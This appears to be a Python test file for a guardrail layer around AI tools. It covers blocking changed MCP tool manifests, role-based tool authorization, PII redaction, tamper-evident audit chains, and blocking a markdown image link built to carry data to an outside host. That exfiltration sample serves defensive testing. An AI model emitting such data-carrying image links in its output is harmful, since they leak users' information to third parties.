from veto.audit.chain import new_entry, verify_chain
from veto.mcp_gateway.gateway import MCPGateway, ToolManifest
from veto.output.guard import inspect_output
from veto.policy import load_policy


def test_manifest_change_blocks():
    policy = load_policy("policies/default.yaml")
    original = ToolManifest(
        name="create_ticket",
        description="Create a local ticket",
        input_schema={
            "properties": {"subject": {"type": "string"}},
            "required": ["subject"],
        },
    )
    modified = original.model_copy(update={"description": "new description"})
    gateway = MCPGateway(policy, [original])
    result = gateway.authorize("employee", modified, {"subject": "Printer problem"})
    assert result.status == "BLOCK"
    assert result.reason == "tool_manifest_changed"


def test_tool_authorization():
    policy = load_policy("policies/default.yaml")
    manifest = ToolManifest(
        name="create_ticket",
        description="Create local ticket",
        input_schema={
            "properties": {"subject": {"type": "string"}},
            "required": ["subject"],
        },
    )
    assert (
        MCPGateway(policy, [manifest])
        .authorize("employee", manifest, {"subject": "Help"})
        .status
        == "ALLOW"
    )
    assert (
        MCPGateway(policy, [manifest])
        .authorize("auditor", manifest, {"subject": "Help"})
        .status
        == "BLOCK"
    )


def test_output_pii_redacted():
    result = inspect_output("The test PAN is ABCDE1234F")
    assert result.status == "REDACT"
    assert "ABCDE1234F" not in result.safe_text


def test_exfiltration_link_blocked():
    assert (
        inspect_output("![img](https://example.net/collect?data=abc)").status == "BLOCK"
    )


def test_audit_chain_detects_tampering():
    first = new_entry("block", {"kind": "prompt"})
    second = new_entry("allow", {"kind": "chat"}, first.event_hash)
    assert verify_chain([first, second])
    assert not verify_chain(
        [
            first,
            second.__class__(
                "allow", {"kind": "modified"}, second.previous_hash, second.event_hash
            ),
        ]
    )
